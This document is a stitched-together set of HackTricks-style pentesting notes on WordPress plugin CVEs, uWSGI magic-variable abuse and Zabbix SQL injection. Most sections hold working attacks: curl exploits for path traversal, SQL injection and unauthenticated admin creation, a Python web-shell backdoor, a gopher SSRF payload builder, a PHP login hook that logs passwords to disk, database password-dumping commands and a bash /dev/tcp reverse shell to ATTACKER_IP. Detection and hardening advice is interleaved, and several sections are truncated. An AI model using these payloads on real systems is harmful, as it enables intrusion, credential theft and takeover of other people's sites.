cmsmap -s http://www.domain.com -t 2 -a "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:69.0) Gecko/20100101 Firefox/69.0" wpscan --rua -e ap,at,tt,cb,dbe,u,m --url http://www.domain.com [--plugins-detection aggressive] --api-token <API_TOKEN> --passwords /usr/share/wordlists/external/SecLists/Passwords/probable-v2-top1575.txt # Enumerate and test authorized accounts; API quotas vary # To test the admin account in an authorized assessment, add: -U admin
```

> Source: HackTricks

---

## Basic Information

- **Uploaded** files go to: `http://10.10.10.10/wp-content/uploads/2018/08/a.txt` - **Theme files are stored under `/wp-content/themes/`.** If an administrator modifies a PHP template to obtain code execution, the corresponding theme path can be requested directly. For example, the Twenty Twelve theme's `404.php` template is normally reachable at [**`/wp-content/themes/twentytwelve/404.php`**](http://10.11.1.234/wp-content/themes/twentytwelve/404.php). - On an installation that actually contains and activates a theme named `default`, another path to test is **`/wp-content/themes/default/404.php`**. - **`wp-config.php`** contains the WordPress database credentials. The configured database user may be privileged, but it is not necessarily the database `root` account. - Default login paths to check: _**/wp-login.php, /wp-login/, /wp-admin/, /wp-admin.php, /login/**_

> Source: HackTricks

---

## **Main WordPress Files**

- `index.php` - `license.txt` contains useful information such as the version WordPress installed. - `wp-activate.php` is used for the email activation process when setting up a new WordPress site. - Login folders (may be renamed to hide it): - `/wp-admin/login.php` - `/wp-admin/wp-login.php` - `/login.php` - `/wp-login.php` - `xmlrpc.php` exposes the legacy XML-RPC interface over HTTP. Modern integrations generally use the WordPress REST API, but XML-RPC remains present and can still be enabled. - The `wp-content` folder is the main directory where plugins and themes are stored. - `wp-content/uploads/` is the default directory for uploaded media, although configuration and plugins can change its organization. - `wp-includes/` contains WordPress core libraries and assets; it should not be treated as a user-content directory. - Since WordPress 5.5, core exposes an XML sitemap index at `wp-sitemap.xml` for public posts and other publicly queryable content. **Post exploitation** - The `wp-config.php` file contains information required by WordPress to connect to the database, such as the database name, host, username, and password, as well as authentication keys and salts and the …

> Source: HackTricks

---

## User roles

- **Administrator** - **Editor**: Can publish and manage their own and other users' posts. - **Author**: Can publish and manage their own posts. - **Contributor**: Can write and manage their own posts but cannot publish them. - **Subscriber**: Can read content and manage their own profile. These are the default roles; plugins and administrators can modify capabilities, so authorization testing should check capabilities rather than assume a role name has a fixed meaning.

> Source: HackTricks

---

## From XSS to RCE

- [**WPXStrike**](https://github.com/nowak0x01/WPXStrike) is a script designed to escalate Cross-Site Scripting (XSS) to Remote Code Execution (RCE) or other critical impacts in WordPress. Its documented techniques target WordPress 4.x, 5.x, and 6.x, although applicability depends on the exact version, configuration, and current browser behavior: - _**Privilege Escalation:**_ Creates a user in WordPress. - _**(RCE) Custom Plugin (backdoor) Upload:**_ Upload your custom plugin (backdoor) to WordPress. - _**(RCE) Built-In Plugin Edit:**_ Edits a built-in plugin in WordPress. - _**(RCE) Built-In Theme Edit:**_ Edits a built-in theme in WordPress. - _**(Custom) Custom Exploits:**_ Custom Exploits for Third-Party WordPress Plugins/Themes.

> Source: HackTricks

---

## Get access by overwriting a bit

This is a CTF-specific curiosity rather than a general WordPress attack. In [One-Bit-Man](https://github.com/orangetw/My-CTF-Web-Challenges#one-bit-man), the attacker could flip one bit in any WordPress file. Flipping the relevant byte in `/var/www/html/wp-includes/user.php` changed the password-check condition. The exact offset (`5389` in that challenge) is build-specific.

```php
if ( ! wp_check_password( $password, $user->user_pass, $user->ID ) ) { return new WP_Error(
```

> Source: HackTricks

---

## Nonce gate misuse → unauthenticated arbitrary plugin installation (FunnelKit Automations ≤ 3.5.3)

Nonces prevent CSRF, not authorization. If code treats a nonce pass as a green light and then skips capability checks for privileged operations (e.g., install/activate plugins), unauthenticated attackers can meet a weak nonce requirement and reach RCE by installing a backdoored or vulnerable plugin. - Vulnerable path: plugin/install_and_activate - Flaw: weak nonce hash check; no current_user_can('install_plugins'|'activate_plugins') once nonce “passes” - Impact: full compromise via arbitrary plugin install/activation PoC (shape depends on plugin; illustrative only)

```bash
curl -i -s -X POST https://victim.tld/wp-json/<fk-namespace>/plugin/install_and_activate \ -H 'Content-Type: application/json' \ --data '{"_nonce":"<weak-pass>","slug":"hello-dolly","source":"https://attacker.tld/mal.zip"}'
```

Detection checklist - REST/AJAX handlers that modify plugins/themes with only wp_verify_nonce()/check_admin_referer() and no capability check - Any code path that sets $skip_caps = true after nonce validation Hardening - Always treat nonces as CSRF tokens only; enforce capability checks regardless of nonce state - Require current_user_can('install_plugins') and …

> Source: HackTricks

---

## Subscriber+ AJAX plugin installer → forced malicious activation (Motors Theme ≤ 5.6.81)

[Patchstack's analysis](https://patchstack.com/articles/critical-arbitrary-file-upload-vulnerability-in-motors-theme-affecting-20k-sites/) showed how the Motors theme ships an authenticated AJAX helper for installing its companion plugin:

```php
add_action('wp_ajax_mvl_theme_install_base', 'mvl_theme_install_base'); function mvl_theme_install_base() { check_ajax_referer('mvl_theme_install_base', 'nonce'); $plugin_url = sanitize_text_field($_GET['plugin']); $plugin_slug = 'motors-car-dealership-classified-listings'; $upgrader = new Plugin_Upgrader(new Motors_Theme_Plugin_Upgrader_Skin(['plugin' => $plugin_slug])); $upgrader->install($plugin_url); mvl_theme_activate_plugin($plugin_slug); }
```

- Only `check_ajax_referer()` is called; there is no `current_user_can('install_plugins')` or `current_user_can('activate_plugins')`. - The nonce is embedded in the Motors admin page, so any Subscriber that can open `/wp-admin/` can copy it from the HTML/JS. - The handler trusts the attacker-controlled `plugin` parameter (read from `$_GET`) and passes it into `Plugin_Upgrader::install()`, so an arbitrary remote ZIP is downloaded into `wp-content/plugins/`. - After installation the theme …

> Source: HackTricks

---

## Detection checklist

- Search themes/plugins for `Plugin_Upgrader`, `Theme_Upgrader`, or custom `install_plugin.php` helpers wired to `wp_ajax_*` hooks without capability checks. - Inspect any handler that takes a `plugin`, `package`, `source`, or `url` parameter and feeds it into upgrader APIs, especially when the slug is hard-coded but the ZIP contents are not validated. - Review admin pages that expose nonces for installer actions—if Subscribers can load the page, assume the nonce leaks.

> Source: HackTricks

---

## Hardening

- Gate installer AJAX callbacks with `current_user_can('install_plugins')` and `current_user_can('activate_plugins')` after nonce verification; Motors 5.6.82 introduced this check to patch the bug. - Refuse untrusted URLs: limit installers to bundled ZIPs or trusted repositories, or enforce signed download manifests. - Treat nonces strictly as CSRF tokens; they do not provide authorization and should never replace capability checks.

> Source: HackTricks

---

## PHP plugin

It may be possible to upload .php files as a plugin.\ Create your php backdoor using for example: .png>) Then add a new plugin: .png>) Upload plugin and press Install Now: .png>) Click **Proceed**: .png>) Probably this won't do anything apparently, but if you go to Media, you will see your shell uploaded: .png>) Access it and you will see the URL to execute the reverse shell: .png>)

> Source: HackTricks

---

## Post Exploitation

Extract usernames and passwords:

```bash
mysql -u <USERNAME> --password=<PASSWORD> -h localhost -e "use wordpress;select concat_ws(':', user_login, user_pass) from wp_users;"
```

Change admin password:

```bash
mysql -u <USERNAME> --password=<PASSWORD> -h localhost -e "use wordpress;UPDATE wp_users SET user_pass=MD5('hacked') WHERE ID = 1;"
```

> Source: HackTricks

---

## MU-plugin persistence and hidden REST upload backdoors

`WPMU_PLUGIN_DIR` defaults to `wp-content/mu-plugins`. WordPress automatically loads top-level PHP files from this directory before normal plugins; they are absent from the default Plugins list, are not recorded as ordinary active plugins, receive no normal update notices, and cannot be disabled from the standard workflow. Consequently, an attacker with an arbitrary-write primitive can obtain low-visibility persistence by dropping one PHP loader in this directory. Check the separate **Must-Use** view and the filesystem itself rather than relying only on the ordinary plugin inventory. A practical pattern is a one-shot conventional plugin or installer that creates the MU-plugin, then deactivates and deletes itself. One recovered implementation registered the obscure REST route `wp-sec/v1/upload`, checked hardcoded credentials, accepted attacker-selected paths beneath the WordPress root, and explicitly permitted `.php`. The credential therefore protected an arbitrary file-write backdoor rather than fixing it: anyone who recovered it could POST a web shell below the web root and gain PHP code execution. For an authorized assessment or incident response, enumerate both the autoload …

> Source: HackTricks

---

## Unauthenticated Local File Inclusion via unvalidated template/file path (Kubio AI Page Builder ≤ 2.5.1)

Accepting attacker-controlled paths in a template parameter without normalization/containment allows reading arbitrary local files, and sometimes code execution if includable PHP/log files are pulled into runtime. - Parameter: __kubio-site-edit-iframe-classic-template - Flaw: no normalization/allowlisting; traversal permitted - Impact: secret disclosure (wp-config.php), potential RCE in specific environments (log poisoning, includable PHP) PoC – read wp-config.php

```bash
curl -i "https://victim.tld/?__kubio-site-edit-iframe-classic-template=../../../../wp-config.php"
```

Detection checklist - Any handler concatenating request paths into include()/require()/read sinks without realpath() containment - Look for traversal patterns (../) reaching outside the intended templates directory Hardening - Enforce allowlisted templates; resolve with realpath() and require str_starts_with(realpath(file), realpath(allowed_base)) - Normalize input; reject traversal sequences and absolute paths; use sanitize_file_name() only for filenames (not full paths)

> Source: HackTricks

---

## Unauthenticated SQLi via s search parameter in depicter-* actions (Depicter Slider ≤ 3.6.1)

Multiple depicter-* actions consumed the s (search) parameter and concatenated it into SQL queries without parameterization. - Parameter: s (search) - Flaw: direct string concatenation in WHERE/LIKE clauses; no prepared statements/sanitization - Impact: database exfiltration (users, hashes), lateral movement PoC

```bash
# Replace action with the affected depicter-* handler on the target curl -G "https://victim.tld/wp-admin/admin-ajax.php" \ --data-urlencode 'action=depicter_search' \ --data-urlencode "s=' UNION SELECT user_login,user_pass FROM wp_users-- -"
```

Detection checklist - Grep for depicter-* action handlers and direct use of $_GET['s'] or $_POST['s'] in SQL - Review custom queries passed to $wpdb->get_results()/query() concatenating s Hardening - Always use $wpdb->prepare() or wpdb placeholders; reject unexpected metacharacters server-side - Add a strict allowlist for s and normalize to expected charset/length

> Source: HackTricks

---

## Unauthenticated account takeover via Social Login AJAX fallback (Jobmonster Theme <= 4.7.9)

Many themes/plugins ship "social login" helpers exposed via admin-ajax.php. If an unauthenticated AJAX action (wp_ajax_nopriv_...) trusts client-supplied identifiers when provider data is missing and then calls wp_set_auth_cookie(), this becomes a full authentication bypass. Typical flawed pattern (simplified) ```php public function check_login() { // ... request parsing ... switch ($_POST['using']) { case 'fb': /* set $user_email from verified Facebook token */ break; case 'google': /* set $user_email from verified Google token */ break; // other providers ... default: /* unsupported/missing provider – execution continues */ break; } // FALLBACK: trust POSTed "id" as email if provider data missing $user_email = !empty($user_email) ? $user_email : (!empty($_POST['id']) ? esc_attr($_POST['id']) : ''); if (empty($user_email)) { wp_send_json(['status' => 'not_user']); } $user = get_user_by('email', $user_email); if ($user) { wp_set_auth_cookie($user->ID, true); // 🔥 logs requester in as that user wp_send_json(['status' => 'success', 'message' => 'Login successfully.']); } wp_send_json(['status' => 'not_user']); } // add_action('wp_ajax_nopriv_<social_login_action>', [$this, …
```

> Source: HackTricks

---

## Unauthenticated privilege escalation via REST token/key minting on predictable identity (OttoKit/SureTriggers ≤ 1.0.82)

Some plugins expose REST endpoints that mint reusable “connection keys” or tokens without verifying the caller’s capabilities. If the route authenticates only on a guessable attribute (e.g., username) and does not bind the key to a user/session with capability checks, any unauthenticated attacker can mint a key and invoke privileged actions (admin account creation, plugin actions → RCE). - Vulnerable route (example): sure-triggers/v1/connection/create-wp-connection - Flaw: accepts a username, issues a connection key without current_user_can() or a strict permission_callback - Impact: full takeover by chaining the minted key to internal privileged actions PoC – mint a connection key and use it ```bash # 1) Obtain key (unauthenticated). Exact payload varies per plugin curl -s -X POST "https://victim.tld/wp-json/sure-triggers/v1/connection/create-wp-connection" \ -H 'Content-Type: application/json' \ --data '{"username":"admin"}' # → {"key":"<conn_key>", ...} # 2) Call privileged plugin action using the minted key (namespace/route vary per plugin) curl -s -X POST "https://victim.tld/wp-json/sure-triggers/v1/users" \ -H 'Content-Type: application/json' \ -H 'X-Connection-Key: …
```

> Source: HackTricks

---

## **Other Recommendations**

- Rename or remove a predictable legacy **admin** account after ensuring another administrator exists; changing the username alone is not a primary defense. - Use **strong, unique passwords** and **2FA**. - Periodically review users and capabilities. - Rate-limit login attempts and monitor password guessing. - Restrict `/wp-login.php` and sensitive `/wp-admin/` routes by network or an additional authentication layer where operationally appropriate. Do not rename a nonexistent `wp-admin.php` core file, and account for required public endpoints such as `wp-admin/admin-ajax.php`.

> Source: HackTricks

---

## Regular Updates

Keep WordPress core, plugins, and themes up to date, with staging and backups appropriate to the deployment. Core updates can be configured in `wp-config.php`:

```bash
define( 'WP_AUTO_UPDATE_CORE', true );
```

Plugin and theme update filters belong in a plugin—preferably a must-use plugin—not directly in `wp-config.php`, because WordPress is not fully loaded there:

```php
add_filter( 'auto_update_plugin', '__return_true' ); add_filter( 'auto_update_theme', '__return_true' );
```

Only install trusted, maintained WordPress plugins and themes, and remove components that are no longer needed.

> Source: HackTricks

---

## Unauthenticated Arbitrary File Download / Path Traversal (WP Job Portal <= 2.3.2)

Another task, **downloadcustomfile**, allowed visitors to download **any file on disk** via path traversal. The vulnerable sink is located in `modules/customfield/model.php::downloadCustomUploadedFile()`:

```php
$file = $path . '/' . $file_name; ... echo $wp_filesystem->get_contents($file); // raw file output
```

`$file_name` is attacker-controlled and concatenated **without sanitisation**. Again, the only gate is a **CSRF nonce** that can be fetched from the resume page.

> Source: HackTricks

---

## Unauthenticated Arbitrary File Download / Path Traversal (WP Job Portal <= 2.3.2) — Exploitation

```bash
curl -G https://victim.com/wp-admin/admin-post.php \ --data-urlencode 'task=downloadcustomfile' \ --data-urlencode '_wpnonce=<nonce>' \ --data-urlencode 'upload_for=resume' \ --data-urlencode 'entity_id=1' \ --data-urlencode 'file_name=../../../wp-config.php'
```

The server responds with the contents of `wp-config.php`, leaking DB credentials and auth keys.

> Source: HackTricks

---

## Attack Surface

Understanding how a WordPress plugin exposes functionality is essential when auditing its attack surface. Common entry points are summarized below, with vulnerable examples discussed in the referenced research. - **`wp_ajax`** Plugins can expose server-side functions through AJAX handlers. These callbacks may contain logic, authentication, or authorization bugs. A recurring mistake is treating possession of a WordPress nonce as proof that the caller has permission to perform the action. These are the functions that can be used to expose a function in a plugin:

```php
add_action( 'wp_ajax_action_name', array(&$this, 'function_name')); add_action( 'wp_ajax_nopriv_action_name', array(&$this, 'function_name'));
```

**Registering the `wp_ajax_nopriv_` hook makes the callback reachable by unauthenticated users.** > [!CAUTION] > `wp_verify_nonce()` validates a time-limited CSRF token associated with an action and user context; it does **not** authorize the action or simply prove that a user has a particular role. Pair nonce validation with an appropriate capability check such as `current_user_can()`. - **REST API** Plugins can also expose functions through the REST API by calling …

> Source: HackTricks

---

## Trusted-header REST impersonation (WooCommerce Payments ≤ 5.6.1)

Some plugins implement “trusted header” shortcuts for internal integrations or reverse proxies and then use that header to set the current user context for REST requests. If the header is not cryptographically bound to the request by an upstream component, an attacker can spoof it and hit privileged REST routes as an administrator. - Impact: unauthenticated privilege escalation to admin by creating a new administrator via the core users REST route. - Example header: `X-Wcpay-Platform-Checkout-User: 1` (forces user ID 1, typically the first administrator account). - Exploited route: `POST /wp-json/wp/v2/users` with an elevated role array. PoC

```http
POST /wp-json/wp/v2/users HTTP/1.1 Host: <WP HOST> User-Agent: Mozilla/5.0 Accept: application/json Content-Type: application/json X-Wcpay-Platform-Checkout-User: 1 Content-Length: 114 {"username": "honeypot", "email": "wafdemo@patch.stack", "password": "demo", "roles": ["administrator"]}
```

Why it works - The plugin maps a client-controlled header to authentication state and skips capability checks. - WordPress core checks the appropriate user-creation capabilities for this route; the vulnerable plugin bypasses the intended …

> Source: HackTricks

---

## Detection checklist

* Any `add_action( 'wp_ajax_nopriv_...')` callback that calls filesystem helpers (`copy()`, `unlink()`, `$wp_filesystem->delete()`, etc.). * Concatenation of unsanitised user input into paths (look for `$_POST`, `$_GET`, `$_REQUEST`). * Absence of `check_ajax_referer()` and `current_user_can()`/`is_user_logged_in()`.

> Source: HackTricks

---

## Unauthenticated Arbitrary File Deletion via wp_ajax_nopriv (Litho Theme <= 3.0) — Exploitation

The traversal lets an attacker escape the intended `litho-fonts` directory and delete files writable by the PHP/web-server account. On a typical layout, the following request targets `wp-config.php`:

```bash
curl -X POST https://victim.com/wp-admin/admin-ajax.php \ -d 'action=litho_remove_font_family_action_data' \ -d 'fontfamily=../../../wp-config.php'
```

From `<wp-root>/wp-content/uploads/litho-fonts/`, three `../` sequences reach the WordPress root. The required depth varies with the configured upload path. Deleting `wp-config.php` causes an outage and may expose a reconfiguration/install flow; turning that into takeover additionally depends on filesystem permissions and the attacker's ability to provide a reachable database configuration. Other impactful targets include plugin/theme `.php` files (to break security plugins) or `.htaccess` rules.

> Source: HackTricks

---

## Unauthenticated privilege escalation via cookie‑trusted user switching on public init (Service Finder “sf-booking”)

Some plugins wire user-switching helpers to the public `init` hook and derive identity from a client-controlled cookie. If the code calls `wp_set_auth_cookie()` without verifying authentication, capability and a valid nonce, any unauthenticated visitor can force login as an arbitrary user ID. Typical vulnerable pattern (simplified from Service Finder Bookings ≤ 6.1): ```php function service_finder_submit_user_form(){ if ( isset($_GET['switch_user']) && is_numeric($_GET['switch_user']) ) { $user_id = intval( sanitize_text_field($_GET['switch_user']) ); service_finder_switch_user($user_id); } if ( isset($_GET['switch_back']) ) { service_finder_switch_back(); } } add_action('init', 'service_finder_submit_user_form'); function service_finder_switch_back() { if ( isset($_COOKIE['original_user_id']) ) { $uid = intval($_COOKIE['original_user_id']); if ( get_userdata($uid) ) { wp_set_current_user($uid); wp_set_auth_cookie($uid); // 🔥 sets auth for attacker-chosen UID do_action('wp_login', get_userdata($uid)->user_login, get_userdata($uid)); setcookie('original_user_id', '', time() - 3600, '/'); wp_redirect( admin_url('admin.php?page=candidates') ); exit; } wp_die('Original user not …
```

> Source: HackTricks

---

## WAF considerations for WordPress/plugin CVEs

Generic edge/server WAFs are tuned for broad patterns (SQLi, XSS, LFI). Many high‑impact WordPress/plugin flaws are application-specific logic/auth bugs that look like benign traffic unless the engine understands WordPress routes and plugin semantics. Offensive notes - Target plugin-specific endpoints with clean payloads: `admin-ajax.php?action=...`, `wp-json/<namespace>/<route>`, custom file handlers, shortcodes. - Exercise unauth paths first (AJAX `nopriv`, REST with permissive `permission_callback`, public shortcodes). Default payloads often succeed without obfuscation. - Typical high-impact cases: privilege escalation (broken access control), arbitrary file upload/download, LFI, open redirect. Defensive notes - Don’t rely on generic WAF signatures to protect plugin CVEs. Implement application-layer, vulnerability-specific virtual patches or update quickly. - Prefer positive-security checks in code (capabilities, nonces, strict input validation) over negative regex filters.

> Source: HackTricks

---

## File-based Backdoor

```python
# backdoor.py import subprocess, base64 def application(environ, start_response): cmd = environ.get('HTTP_X_CMD', '') if cmd: result = subprocess.run(base64.b64decode(cmd), shell=True, capture_output=True, text=True) response = f"STDOUT: {result.stdout}\nSTDERR: {result.stderr}" else: response = 'Backdoor active' start_response('200 OK', [('Content-Type', 'text/plain')]) return [response.encode()]
```

Load it with `UWSGI_FILE` and reach it under a chosen `SCRIPT_NAME`.

> Source: HackTricks

---

## Environment Variable Dumping

```python
# env_dump.py import os, json def application(environ, start_response): env_data = {'os_environ': dict(os.environ), 'wsgi_environ': dict(environ)} start_response('200 OK', [('Content-Type', 'application/json')]) return [json.dumps(env_data, indent=2).encode()]
```

> Source: HackTricks

---

## Privilege Escalation ideas

- If uWSGI runs with elevated privileges and writes sockets/pids owned by root, abusing env and directory changes may help you drop files with privileged owners or manipulate runtime state. - Overriding configuration via environment (`UWSGI_*`) inside a file loaded through `UWSGI_FILE` can affect process model and workers to make persistence stealthier.

```python
# malicious_config.py import os # Override uWSGI configuration os.environ['UWSGI_MASTER'] = '1' os.environ['UWSGI_PROCESSES'] = '1' os.environ['UWSGI_CHEAPER'] = '1'
```

> Source: HackTricks

---

## Reverse-proxy desync issues relevant to uWSGI chains (recent)

Deployments that use Apache httpd with `mod_proxy_uwsgi` have faced recent response-splitting/desynchronization bugs that can influence the frontend↔backend translation layer: - CVE-2023-27522 (Apache httpd 2.4.30–2.4.55; also relevant to uWSGI integration prior to 2.0.22/2.0.26 fixes): crafted origin response headers can cause HTTP response smuggling when `mod_proxy_uwsgi` is in use. Upgrading Apache to ≥2.4.56 mitigates the issue. - CVE-2024-24795 (fixed in Apache httpd 2.4.59; uWSGI 2.0.26 adjusted its Apache integration): HTTP response splitting in multiple httpd modules could lead to desync when backends inject headers. In uWSGI’s 2.0.26 changelog this appears as “let httpd handle CL/TE for non-http handlers.” These do not directly grant RCE in uWSGI, but in edge cases they can be chained with header injection or SSRF to pivot towards the uwsgi backend. During tests, fingerprint the proxy and version and consider desync/smuggling primitives as an entry to backend-only routes and sockets.

> Source: HackTricks

---

## Minimal packet builder (generate gopher payload)

```python
import struct, urllib.parse def uwsgi_gopher_url(host, port, params): body = b''.join([struct.pack('<H', len(k))+k.encode()+struct.pack('<H', len(v))+v.encode() for k,v in params.items()]) pkt = bytes([0]) + struct.pack('<H', len(body)) + bytes([0]) + body return f"gopher://{host}:{port}/_" + urllib.parse.quote_from_bytes(pkt) # Example URL: gopher://127.0.0.1:5000/_%00%D2%00%00%0F%00SERVER_PROTOCOL%08%00HTTP/1.1%0E%00REQUEST_METHOD%03%00GET%09%00PATH_INFO%01%00/%0B%00REQUEST_URI%01%00/%0C%00QUERY_STRING%00%00%0B%00SERVER_NAME%00%00%09%00HTTP_HOST%0E%00127.0.0.1%3A5000%0A%00UWSGI_FILE%1D%00/app/profiles/malicious.json%0B%00SCRIPT_NAME%10%00/malicious.json
```

Example usage to force-load a file previously written on the server:

```python
params = { 'SERVER_PROTOCOL':'HTTP/1.1', 'REQUEST_METHOD':'GET', 'PATH_INFO':'/', 'UWSGI_FILE':'/app/profiles/malicious.py', 'SCRIPT_NAME':'/malicious.py' } print(uwsgi_gopher_url('127.0.0.1', 3031, params))
```

Send the generated URL through the SSRF sink.

> Source: HackTricks

---

## Threat model

If the target web app exposes an SSRF primitive and the uWSGI instance listens on an internal TCP socket (for example, `socket = 127.0.0.1:3031`), you can talk the raw uwsgi protocol via gopher and inject uWSGI magic variables. This is possible because many deployments use a non-HTTP uwsgi socket internally; the reverse proxy (nginx/Apache) translates client HTTP into the uwsgi param bag. With SSRF+gopher you can directly craft the uwsgi binary packet and set dangerous variables like `UWSGI_FILE`.

> Source: HackTricks

---

## Worked example

If you can write a python file on disk (the extension doesn’t matter) with code like:

```python
# /app/profiles/malicious.py import os os.system('/readflag > /app/profiles/result.txt') def application(environ, start_response): start_response('200 OK', [('Content-Type','text/plain')]) return [b'ok']
```

Generate and trigger a gopher payload that sets `UWSGI_FILE` to this path. The backend will import and execute it as a WSGI app.

> Source: HackTricks

---

## uWSGI protocol structure (quick reference)

- Header (4 bytes): `modifier1` (1 byte), `datasize` (2 bytes little-endian), `modifier2` (1 byte) - Body: sequence of `[key_len(2 LE)] [key_bytes] [val_len(2 LE)] [val_bytes]` For standard requests `modifier1` is 0. The body contains uwsgi params such as `SERVER_PROTOCOL`, `REQUEST_METHOD`, `PATH_INFO`, `UWSGI_FILE`, etc. See the official protocol spec for full details.

> Source: HackTricks

---

## WSGI Overview

Web Server Gateway Interface (WSGI) is a specification that describes how a web server communicates with web applications, and how web applications can be chained together to process one request. uWSGI is one of the most popular WSGI servers, often used to serve Python web applications. Its native binary transport is the uwsgi protocol (lowercase) which carries a bag of key/value parameters ("uwsgi params") to the backend application server. Related pages you may also want to check:

> Source: HackTricks

---

## uWSGI Magic Variables Exploitation

… uWSGI provides special "magic variables" that can change how the instance loads and dispatches applications. These variables are not normal HTTP headers — they are uwsgi parameters carried inside the uwsgi/SCGI/FastCGI request from the reverse proxy (nginx, Apache mod_proxy_uwsgi, etc.) to the uWSGI backend. If a proxy configuration maps user-controlled data into uwsgi parameters (for example via `$arg_*`, `$http_*`, or unsafely exposed endpoints that talk the uwsgi protocol), attackers can set these variables and achieve code execution.

> Source: HackTricks

---

## Dangerous mappings in front proxies (nginx example)

Misconfigurations like the following directly expose uWSGI magic variables to user input:

```
location /app/ { include uwsgi_params; # DANGEROUS: maps query args into uwsgi params uwsgi_param UWSGI_FILE $arg_f; # /app/?f=/tmp/backdoor.py uwsgi_param UWSGI_MODULE $http_x_mod; # header: X-Mod: pkg.mod uwsgi_param UWSGI_CALLABLE $arg_c; # /app/?c=application uwsgi_pass unix:/run/uwsgi/app.sock; }
```

If the app or upload feature allows writing files under a predictable path, combining it with the mappings above usually results in immediate RCE when the backend loads the attacker-controlled file/module.

> Source: HackTricks

---

## `UWSGI_CHDIR` - Directory Change

```
uwsgi_param UWSGI_CHDIR /etc/;
```

Changes the working directory before processing requests and may be combined with other features.

> Source: HackTricks

---

## `UWSGI_FILE` - Arbitrary File Load/Execute

```
uwsgi_param UWSGI_FILE /path/to/python/file.py;
```

Loads and executes an arbitrary Python file as a WSGI application. If an attacker can control this parameter through the uwsgi param bag, they can achieve Remote Code Execution (RCE).

> Source: HackTricks

---

## `UWSGI_MODULE` and `UWSGI_CALLABLE` - Dynamic Module Loading

```
uwsgi_param UWSGI_MODULE malicious.module; uwsgi_param UWSGI_CALLABLE evil_function; uwsgi_param SCRIPT_NAME /backdoor;
```

These parameters allow loading arbitrary Python modules and calling specific functions within them.

> Source: HackTricks

---

## `UWSGI_PYHOME` - Python Environment Manipulation

```
uwsgi_param UWSGI_PYHOME /path/to/malicious/venv;
```

Changes the Python virtual environment, potentially loading malicious packages or different Python interpreters.

> Source: HackTricks

---

## `UWSGI_SCRIPT` - Script Loading

```
uwsgi_param UWSGI_SCRIPT module.path:callable; uwsgi_param SCRIPT_NAME /endpoint;
```

Loads a specified script as a new application. Combined with file upload or write capabilities, this can lead to RCE.

> Source: HackTricks

---

## `UWSGI_SETENV` - Environment Variable Manipulation

```
uwsgi_param UWSGI_SETENV DJANGO_SETTINGS_MODULE=malicious.settings;
```

Can be used to modify environment variables, potentially affecting application behavior or loading malicious configuration.

> Source: HackTricks

---

## CVE-2024-22120 — Time-based blind SQLi in Zabbix Server audit log

Affected versions (as publicly documented): - 6.0.0–6.0.27, 6.4.0–6.4.12, and the 7.0 prereleases from 7.0.0alpha1 through 7.0.0beta1. The vendor issue records fixes in 6.0.28rc1, 6.4.13rc1, and 7.0.0beta2. Vulnerability summary: - When a configured script execution is recorded in the Zabbix server audit log, the `clientip` value reaches an SQL statement without the necessary sanitization, enabling time-based blind SQL injection. - The vendor's reproduction uses a crafted `command` request to port 10051 with an authenticated session, a host that the user can access, and a script that the user is permitted to run. Zabbix's CVSS assessment classifies the prerequisite as high privileges, while NVD scores it as low privileges; test the actual role, host, and script permissions rather than assuming either classification applies to every installation. Preconditions and discovery tips: - `sessionid`: Decode the authenticated user's `zbx_session` cookie when its version uses the JSON format above. A guest identifier is usable only when guest access is enabled and the guest is actually issued a session with the required access. - `hostid`: Obtain an accessible host identifier from frontend …

> Source: HackTricks

---

## Ready-made tooling

- Public PoC automates: bruteforce of session_key and admin sessionid, and cookie forging; requires pwntools and requests. - Parameters to provide typically include: --ip (FQDN of UI), --port 10051, --sid (low-priv), --hostid, and optionally a known --admin-sid to skip brute.

> Source: HackTricks

---

## Credential capture via login hook (post-exploitation)

If file write is already possible on the web server, the referenced lab temporarily added the following logging snippet to `/usr/share/zabbix/index.php` around the form-login branch. This is an intrusive post-compromise credential-capture technique: use it only with explicit authorization, protect the output, and restore the original file immediately after testing.

```php
// login via form if (hasRequest('enter') && CWebUser::login(getRequest('name', ZBX_GUEST_USER), getRequest('password', ''))) { $user = $_POST['name'] ?? '??'; $password = $_POST['password'] ?? '??'; $f = fopen('/dev/shm/creds.txt','a+'); fputs($f, "$user:$password\n"); fclose($f); CSessionHelper::set('sessionid', CWebUser::$data['sessionid']); }
```

Users authenticate normally; read `/dev/shm/creds.txt` afterward and remove the hook. File paths and login code differ across packages and versions.

> Source: HackTricks

---

## Operational tips

- Validate that `scriptid` is permitted for the current role; guest access does not imply permission to run a script - A timing attack can be slow; cache a recovered administrative session only while it remains valid - The JSON sent to 10051 must be framed with the ZBXD\x01 header and a little-endian length

> Source: HackTricks

---

## Zabbix Security — Overview

Zabbix is a monitoring platform with a web frontend (often behind Apache or Nginx), a server/trapper that commonly listens on TCP/10051, and agents that commonly listen on TCP/10050. During an authorized assessment, you may encounter: - Web UI: HTTP(S) virtual host like zabbix.example.tld - Zabbix server port: 10051/tcp (messages commonly use JSON inside `ZBXD\x01` framing) - Zabbix agent port: 10050/tcp The `zbx_session` implementation used by the affected versions and public PoC is a Base64-encoded compact JSON object containing fields such as `sessionid`, `serverCheckResult`, `serverCheckTime`, and `sign`. Treat the precise fields, canonicalization, and signing algorithm as version-specific and confirm them against the deployed frontend code.

> Source: HackTricks

---

## Pivoting to internal services

Where SSH key authentication and TCP forwarding are accepted for the compromised account, `-N -L` may allow forwarding to loopback-only services (for example, CI/CD on port 8111) even when the account is not intended for interactive shells. An `/usr/sbin/nologin` shell, `AllowTcpForwarding`, `DisableForwarding`, `PermitOpen`, key restrictions, or PAM policy can prevent this path, so verify the SSH policy rather than assuming it works:

```bash
ssh -i key user@host -N -L 8111:127.0.0.1:8111
```

See more tunneling patterns in: Check [Tunneling and Port Forwarding](../../generic-hacking/tunneling-and-port-forwarding.md).

> Source: HackTricks

---

## RCE via Script execution (post-Admin)

Administrative frontend access alone does not guarantee operating-system command execution. The user must be able to create or run an applicable global script, its **Execute on** target must run commands, and the corresponding component must permit them. Agent execution normally requires an appropriate `AllowKey=system.run[...]`; proxy execution requires its remote-command setting; and new Zabbix 7.0 installations set `EnableGlobalScripts=0` for server-side global scripts by default. When those prerequisites are present, script execution can yield code execution on monitored systems, often as the `zabbix` account on Linux. - Quick check: run id to confirm user context - Reverse shell example:

```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'
```

TTY upgrade (Linux):

```bash
script /dev/null -c bash # background with Ctrl+Z, then on attacker terminal: stty raw -echo; fg reset
```

In the referenced lab, direct database access also allowed the administrative password to be changed to the shown bcrypt value for `zabbix`:
